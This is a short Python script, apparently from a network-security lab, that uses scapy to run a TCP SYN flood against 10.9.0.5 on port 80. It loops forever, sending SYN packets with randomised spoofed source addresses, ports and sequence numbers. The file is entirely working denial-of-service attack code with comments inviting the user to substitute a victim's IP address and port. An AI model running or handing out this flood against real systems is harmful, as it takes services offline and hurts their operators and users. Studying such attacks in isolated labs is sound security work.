#!/bin/env python3
from scapy.all import IP, TCP, send
from ipaddress import IPv4Address
from random import getrandbits

# Target IP address and port number
ip = IP(dst="10.9.0.5")  # Replace with victim IP address
tcp = TCP(dport=80, flags='S')  # Replace with target port number
pkt = ip/tcp

while True:
    pkt[IP].src = str(IPv4Address(getrandbits(32)))  # Random source IP
    pkt[TCP].sport = getrandbits(16)  # Random source port
    pkt[TCP].seq = getrandbits(32)  # Random sequence number
    send(pkt, verbose=0)
